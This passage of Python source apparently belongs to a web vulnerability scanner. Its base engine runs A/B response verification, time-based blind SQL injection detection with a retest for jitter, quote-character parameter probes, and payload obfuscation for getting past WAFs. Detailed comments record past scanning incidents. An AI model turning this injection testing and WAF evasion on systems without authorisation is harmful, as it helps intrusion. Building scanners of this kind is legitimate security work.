                        f"WAF 绕过 A-B 延时不可判定：对照腿中位数 {_ctrl_median:.2f}s / "
                        f"极差 {_ctrl_spread:.2f}s ⇒ 站点本身慢或抖动，延时差无判别力"
                    )
                    return False
                return True
        except Exception:  # noqa: BLE001
            logger.debug("suppressed exception (engine audit)")

        return False

    async def ab_verify(
        self,
        url: str,
        param: str,
        payload_a: str,
        payload_b: str,
        parsed_query: str,
        session,
        normal_resp: Tuple[int, str, Dict]
    ) -> Dict:
        from vulnclaw.core.scanner import safe_request

        url_a = build_attack_url(url, param, payload_a, parsed_query)
        url_b = build_attack_url(url, param, payload_b, parsed_query)
        timeout = settings.timeout

        try:
            tasks = [
                safe_request(url_a, session, method="GET", timeout=timeout),
                safe_request(url_b, session, method="GET", timeout=timeout)
            ]
            results = await asyncio.gather(*tasks, return_exceptions=True)

            if isinstance(results[0], Exception) or isinstance(results[1], Exception):
                return {"verified": False, "reason": "请求失败", "diff_ratio": 0.0}

            if results[0] is None or results[1] is None:
                return {"verified": False, "reason": "safe_request 返回 None", "diff_ratio": 0.0}

            resp_a, resp_b = results[0], results[1]
            status_a, text_a = resp_a[0], resp_a[1]
            status_b, text_b = resp_b[0], resp_b[1]

            # Accuracy fix: If either side is 5xx/429/0 (server instability, throttling, connection failure)
            if status_a in (0, 429) or status_a >= 500 or status_b in (0, 429) or status_b >= 500:
                return {
                    "verified": False,
                    "reason": f"服务器不稳定 (A={status_a}, B={status_b})",
                    "diff_ratio": 0.0
                }

            # Echo-type targets (httpbin, etc.) otherwise A/B must be "different" (echo text different) → False positive
            text_a = self.strip_payload_reflection(text_a, payload_a)
            text_b = self.strip_payload_reflection(text_b, payload_b)

            has_diff, diff_ratio = self.has_response_diff(
                (status_a, text_a, {}),
                (status_b, text_b, {}),
                threshold=0.15
            )

            status_diff = status_a != status_b

            if has_diff or status_diff:
                return {
                    "verified": True,
                    "diff_ratio": diff_ratio,
                    "evidence": f"A/B 差异: {diff_ratio:.1%}, 状态码 {'不同' if status_diff else '相同'}",
                    "url_a": url_a,
                    "url_b": url_b,
                    "status_a": status_a,
                    "status_b": status_b
                }
            else:
                return {"verified": False, "diff_ratio": diff_ratio, "reason": "A/B 响应差异过小"}

        except Exception as e:  # noqa: BLE001
            return {"verified": False, "reason": f"验证请求失败: {e}", "diff_ratio": 0.0}

    async def detect_time_based(
        self,
        url: str,
        param: str,
        payload_sleep: str,
        payload_no_sleep: str,
        parsed_query: str,
        session,
        sleep_seconds: int = 5,
        threshold: float = None
    ) -> Tuple[bool, float]:
        if threshold is None:
            threshold = self.time_based_threshold

        url_sleep = build_attack_url(url, param, payload_sleep, parsed_query)
        url_no_sleep = build_attack_url(url, param, payload_no_sleep, parsed_query)

        try:
            start_sleep = time.time()
            resp_sleep = await async_get(url_sleep, session=session, timeout=sleep_seconds + 5, no_retry=True)
            elapsed_sleep = time.time() - start_sleep

            start_no_sleep = time.time()
            resp_no_sleep = await async_get(url_no_sleep, session=session, timeout=10, no_retry=True)
            elapsed_no_sleep = time.time() - start_no_sleep

            # See docs/records/incidents/2026-09-30-async-get-timeout-status-zero.md — When async_get timeouts, it returns status=0 + "Timeout after ..." instead of throwing an exception ⇒ The original `except asyncio.TimeoutError` is never reached. Its original meaning is "injection request timed out, while the control group is reachable ⇒ strong signal", here explicitly reproduce this meaning.
            if is_timeout_result(resp_sleep) and not is_timeout_result(resp_no_sleep) \
                    and not (isinstance(resp_no_sleep, tuple) and resp_no_sleep[0] == 0):
                return True, float(sleep_seconds + 2)

            diff = elapsed_sleep - elapsed_no_sleep
            if diff > 3.0:
                # 2026-11-18 实扫（demo.testfire.net r3）：单次配对把网络抖动判成了时间盲注
                # —— 报告写「确认延迟 1.8s」，而 curl 复测 search.jsp?query 是 0.55s vs
                # 基线 0.53s（纯抖动）。延迟必须**可复现**才成立：再发一对，两次都超阈值才算。
                # 代价只在"已经超过阈值"的候选上多花一对请求，正常参数零额外开销。
                try:
                    _s2 = time.time()
                    await async_get(url_sleep, session=session, timeout=sleep_seconds + 5, no_retry=True)
                    _e_sleep2 = time.time() - _s2
                    _s3 = time.time()
                    await async_get(url_no_sleep, session=session, timeout=10, no_retry=True)
                    _e_no2 = time.time() - _s3
                    diff2 = _e_sleep2 - _e_no2
                except Exception:  # noqa: BLE001 - 复测失败一律按不可复现处理
                    diff2 = 0.0
                if diff2 <= 3.0:
                    logger.info(
                        "   ⏱️ [时间盲注] 延迟不可复现（首测 %+.2fs > 阈值，复测 %+.2fs）"
                        "⇒ 判网络抖动，不报", diff, diff2)
                    return False, min(diff, diff2)
                return True, min(diff, diff2)
            return False, diff

        except Exception as e:  # noqa: BLE001
            logger.debug(f"时间盲注检测异常: {e}")
            return False, 0.0

    async def probe_param(
        self,
        url: str,
        param: str,
        parsed_query: str,
        session
    ) -> bool:
        """参数级预探测。**本函数是刻意 fail-open 的，不是门禁。**

        返回值语义：True ⇒ 继续全量检测。**当前实现无论如何都返回 True。**

        ⚠️ 2026-10-12 结论 —— 「恒真」是**故意的**，不要把它改成会跳过：

        调用方 `web_injection_engines.py:514` 写的是
            `if not await self.probe_param(...): return None`
        看上去像一道「无响应特征就跳过」的快门禁，而本函数（自 v0.1.0 首提交
        `040ef8e` 起，见 `git log -L 1346,1367:src/vulnclaw/engines/base.py`）
        无条件 `return True` ⇒ 该快门禁从未生效。

        但**让它生效才是引入缺陷**：唯一的判据是 `len(text) > 100`（响应体大小），
        它与「参数是否可注入」没有因果关系 —— 任何返回短响应体的接口
        （`{"id":1}` / `OK` / 空数组）都可能完全可注入。基于它返回 False 会凭空
        制造漏报，且是最恶性的一种：**「我们自己决定不测」被记成「目标没有漏洞」**。
        本项目的 SQLi 漏报事故正是这一族的原形，见
        `docs/records/incidents/2026-09-19-n2-5xx-retry-sqli-miss.md`。
        恒 True 是**检测最彻底**的一侧：全量 payload 一律照跑。

        ⇒ 定性：**坏掉的是判据，不是门。** 真正的快失败门禁在同一调用点下方
        `web_injection_engines.py:528-543` 的 `sqli_fast_fail`：它用 error-based /
        boolean-based / time-based 三类信号判定，且不稳定响应（0/429/5xx）既不当作
        信号也不当作否定依据。本函数不参与过滤。

        保留本函数与这 3 次探针请求，是为了不动冻结的引擎壳 API 与既有调用点
        （只读调用点、不新增过滤）。若将来要省掉这 3 次请求，正确做法是**删掉调用点
        的 `if` 分支**让恒真显式化，而不是让它开始返回 False。

        顺带清理（纯整形，不改行为）：原实现有一行孤立表达式 `settings.timeout`
        （取值即丢弃、无副作用），以及 `except` 分支里那句误导性的
        `"suppressed exception (engine audit)"` 文案（它让人以为异常被审计，其实没有）。
        """
        test_payloads = ["'", '"', "1'", '1"', "test"]

        for probe in test_payloads[:3]:
            try:
                test_url = build_attack_url(url, param, probe, parsed_query)
                resp = await async_get(test_url, session=session, timeout=5, no_retry=True)
                if resp is None:
                    continue
                # Preserve it to avoid changing the number of requests to the target (the original implementation is variable from 1 to 3 times).
                if len(resp[1]) > 100:
                    return True
            except Exception as e:  # noqa: BLE001
                logger.debug(f"probe_param 探针异常（忽略，判定仍为 fail-open）: {e}")
        return True

    def obfuscate_payloads(
        self,
        payloads: List[Tuple[str, str]],
        level: int = 1
    ) -> List[Tuple[str, str]]:
        if not self.enable_obfuscation:
            return payloads

        # ============================================================
        #
        # Note: This is a synchronous def method, which can only be used in synchronous or asynchronous contexts where 'payload is known to be small'.
        # ============================================================
        return self._obfuscate_payloads_sync(payloads, level)

    async def obfuscate_payloads_async(
        self,
        payloads: List[Tuple[str, str]],
        level: int = 1
    ) -> List[Tuple[str, str]]:
        """异步入口：优先使用，统一处理"payload 大时 offload 到 worker 线程"。

        协程里调用请用这个方法；同步上下文里调用 obfuscate_payloads()，它会在
        小 payload 场景原地跑，大 payload 场景 fallback 到同步版（退化阻塞但功能正确）。
        """
        if not self.enable_obfuscation:
            return payloads
        if len(payloads) > 50:
            return await asyncio.to_thread(self._obfuscate_payloads_sync, payloads, level)
        return self._obfuscate_payloads_sync(payloads, level)

    def _obfuscate_payloads_sync(
        self,
        payloads: List[Tuple[str, str]],
        level: int = 1
    ) -> List[Tuple[str, str]]:
        """纯同步、可安全扔进 to_thread 的实现。"""
        result = []
        for payload, desc in payloads:
            result.append((payload, desc))
            if random.random() > 0.3:
                try:
                    mutated = obfuscate_payload(payload, level)
                    if mutated != payload:
                        result.append((mutated, f"{desc}(混淆)"))
                except Exception:  # noqa: BLE001
                    logger.debug("suppressed exception (engine audit)")
        return result

    def extract_params_from_url(self, url: str) -> Dict[str, str]:
        parsed = urlparse(url)
        qs = parse_qs(parsed.query)
        return {k: v[0] if v else '' for k, v in qs.items()}

    def build_full_url(self, url: str, param: str, payload: str, parsed_query: str = '') -> str:
        return build_attack_url(url, param, payload, parsed_query)

    def get_normal_text(self, normal_resp: Tuple[int, str, Dict]) -> str:
        if isinstance(normal_resp, tuple):
            return normal_resp[1]
        # 2026-09-19: The baseline dictionary must be able to retrieve text. Previously, getattr(dict, 'text', '') always returned ""
        # Treat 'empty baseline' as a real baseline: `not rxo.search(normal_text)` is always true (guard as if non-existent, prone to false positives),
        if isinstance(normal_resp, dict):
            return str(normal_resp.get("text", "") or "")
        return getattr(normal_resp, 'text', '')

    def get_normal_status(self, normal_resp: Tuple[int, str, Dict]) -> int:
        if isinstance(normal_resp, tuple):
            return normal_resp[0]
        if isinstance(normal_resp, dict):
            try:
                return int(normal_resp.get("status", 0) or 0)
            except (TypeError, ValueError):
                return 0
        return getattr(normal_resp, 'status', 0)

    def get_headers(self, resp: Tuple[int, str, Dict]) -> CaseInsensitiveDict:
        if isinstance(resp, tuple) and len(resp) > 2:
            return CaseInsensitiveDict.from_dict(resp[2])
        if isinstance(resp, dict) and resp.get("headers"):
            return CaseInsensitiveDict.from_dict(resp["headers"])
        return CaseInsensitiveDict()

    def log_debug(self, message: str) -> None:
        logger.debug(f"[{self.name}] {message}")

    def log_info(self, message: str) -> None:
        logger.info(f"[{self.name}] {message}")

    def log_warning(self, message: str) -> None:
        logger.warning(f"[{self.name}] {message}")

    def log_error(self, message: str) -> None:
        logger.error(f"[{self.name}] {message}")


__all__ = ['BaseEngine', 'CaseInsensitiveDict']

async def _parse_response(resp):
    """统一响应解析：兼容 tuple(status,text[,headers]) 与 aiohttp.ClientResponse 两种格式。"""
    if isinstance(resp, tuple):
        if len(resp) >= 3:
            return resp[0], resp[1] or "", resp[2] if len(resp) > 2 else {}
        elif len(resp) >= 2:
            return resp[0], resp[1] or "", {}
        return 0, "", {}
    status = getattr(resp, 'status', 0)
    text = await resp.text() if hasattr(resp, 'text') and callable(getattr(resp, 'text', None)) else str(resp)
    headers = dict(getattr(resp, 'headers', {}))
    return status, text, headers


# Each round of evaluation/each rescan inherits the count from the previous round. The consequence is the fluctuation in the hit rate (same as target history)
# Not an inherent property of the engine, must be reset across rounds.
#
_WAF_STATE_ATTRS = ("_waf_blocked_count", "_waf_bypass_failed", "_waf_bypass_budget", "_mutation_stage_budget", "_unstable_blocked_count")


def reset_waf_runtime_state(engines=None) -> int:
    """清零引擎实例上的 WAF 阻断/绕过记忆，返回被清理的实例数。

    供评测每轮开始（`scripts/eval_prf.py::_reset_runtime_state_between_rounds`）
    与重扫入口调用；不传 `engines` 时清理注册表里的全部实例。
    """
    if engines is None:
        try:
            from vulnclaw.core.scanner import get_all_engines
            engines = get_all_engines()
        except Exception:  # noqa: BLE001 - Anomaly detection: An abnormal request for a single payload does not affect the entire scan round
            return 0
    cleared = 0
    for _eng in list(engines or []):
        hit = False
        for _attr in _WAF_STATE_ATTRS:
            _v = getattr(_eng, _attr, None)
            if not _v:
                continue
            try:
                _v.clear()
                hit = True
            except AttributeError:
                setattr(_eng, _attr, {})
                hit = True
        if hit:
            cleared += 1
    return cleared
